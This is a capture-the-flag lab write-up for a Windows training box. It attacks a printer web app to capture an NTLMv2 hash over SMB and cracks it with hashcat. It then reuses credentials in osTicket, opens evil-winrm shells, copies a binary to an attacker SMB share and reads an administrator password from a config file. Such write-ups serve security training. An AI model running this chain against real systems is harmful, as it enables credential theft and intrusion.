# Lab Report - Printer Issue


# Overview 
---
- **Difficulty**: Easy
- **Platform**: Windows
- **Link**: https://www.hacksmarter.org/courses/37f6853d-3118-4b69-a563-80ffe81d3d1c

## Resolution Summary 
---
A custom web application on port 5000 allowed us to make outbound SMB authentication requests, allowing us to capture and crack an NTLMv2 hash of the `printer_support` user. Next, we accessed the osTicket (port 80) agent panel using the previously recovered credentials, leading us to discover new credentials for the `ivan.morales` user. After gaining a WinRM session as `ivan.morales`, we discovered a custom binary that was fetching administrator's credentials from a readable file, allowing us to gain administrators access over WinRM and collect the flag. 

# Information Gathering 
---
- First of all, we performed an Nmap scan in order to reveal available services. We discovered web applications running on port 80 and 5000: 
```bash
sudo nmap 10.1.5.246 -p- -vv
```
<p align="center">
  <img src="./assets/Screenshots/1.png" />
</p>


- Upon inspecting the web application on port 5000, we were faced with a login portal: 
```bash
http://10.1.5.246:5000/login
```
<p align="center">
  <img src="./assets/Screenshots/2.png" />
</p>


# Exploitation
---
- Using the credentials `admin:admin`, we gained an authenticated access to application:
```bash
http://10.1.5.246:5000/dashboard
```
<p align="center">
  <img src="./assets/Screenshots/3.png" />
</p>


- Under the `Configuration` tab, we were able to provide an IP address to test printer connectivity. We began by testing the localhost IP address and got a successful connection attempt: 
```bash
http://10.1.5.246:5000/configuration
```
<p align="center">
  <img src="./assets/Screenshots/4.png" />
</p>


- Afterwards, we provided our own IP address to test for outbound connectivity. We noticed that it attempted to connect over port 445: 
```bash
http://10.1.5.246:5000/configuration
```
<p align="center">
  <img src="./assets/Screenshots/5.png" />
</p>


- Knowing that, we started an SMB server in order to catch the connection/authentication attempt: 
```bash
smbserver.py -smb2support share /tmp/test -debug
```

- After querying our own IP address again, we could collect the NTLMv2 hash of the `printer_support` user: 
```bash
http://10.1.5.246:5000/configuration
```
<p align="center">
  <img src="./assets/Screenshots/6.png" />
</p>


- We saved the hash in the `hash.txt` file and cracked it, allowing us to recover the cleartext password of the `printer_support` user: 
```bash
hashcat -m 5600 hash.txt ~/Downloads/rockyou.txt
```
<p align="center">
  <img src="./assets/Screenshots/7.png" />
</p>


- Afterwards, we investigated the application on port 80, which was running osTicket:
```bash
http://10.1.5.246/
```
<p align="center">
  <img src="./assets/Screenshots/8.png" />
</p>


- Having recovered a pair of credentials, we accessed the agent portal and used them to gain an authenticated access to the platform:
```bash
http://10.1.5.246/scp/login.php
```
<p align="center">
  <img src="./assets/Screenshots/9.png" />
</p>
<p align="center">
  <img src="./assets/Screenshots/10.png" />
</p>


- From there, we could access submitted tickets. We noticed that there was a closed ticket, which upon investigation revealed a new set of credentials:
	- We can see the ticket via `Closed` tab -> `This Year`.
```bash
http://10.1.5.246/scp/tickets.php?id=2
```
<p align="center">
  <img src="./assets/Screenshots/11.png" />
</p>


- Next, we confirmed that we gained WinRM access:
```bash
nxc winrm 10.1.5.246 -u 'ivan.morales' -p 'ChipiChapaMagico2026!'
```
<p align="center">
  <img src="./assets/Screenshots/12.png" />
</p>


- Finally, we gained a shell session over WinRM as `ivan.morales`, successfully securing a foothold on the target: 
```bash
evil-winrm -i 10.1.5.246 -u ivan.morales -p 'ChipiChapaMagico2026!'
whoami
```
<p align="center">
  <img src="./assets/Screenshots/13.png" />
</p>


# Privilege Escalation
---
- Under `ivan.morales` Documents' directory, we noticed an executable, which we copied over to our attacking machine using our previous SMB server: 
```powershell
ls C:\Users\ivan.morales\Documents
copy HealthCheck.exe \\10.200.124.2\share\
```
<p align="center">
  <img src="./assets/Screenshots/14.png" />
</p>


- Inspecting the binary using `strings` allowed us to discover that it was looking up credentials from a specific XML configuration file `C:\ProgramData\CustomHealthCheck\config.xml`: 
```bash
strings HealthCheck.exe
```
<p align="center">
  <img src="./assets/Screenshots/15.png" />
</p>


- Therefore, we accessed the XML configuration file on the target and recovered the administrator's password: 
```bash
cat C:\ProgramData\CustomHealthCheck\config.xml
```
<p align="center">
  <img src="./assets/Screenshots/16.png" />
</p>


- We validated the admin's credentials first:
```bash
nxc winrm 10.1.5.246 -u 'Administrator' -p 'CaughtUpInAWorldOfLies1984!'
```
<p align="center">
  <img src="./assets/Screenshots/17.png" />
</p>


- Finally, we authenticated as administrator over WinRM and retrieved the flag: 
```bash
evil-winrm -i 10.1.5.246 -u administrator -p 'CaughtUpInAWorldOfLies1984!'
cat C:\Users\Administrator\Desktop\root.txt;whoami;ipconfig
```
<p align="center">
  <img src="./assets/Screenshots/18.png" />
</p>


# Trophy 
---
**Root.txt → `954187f1ac3f6daebcfac28dc76cd291`**
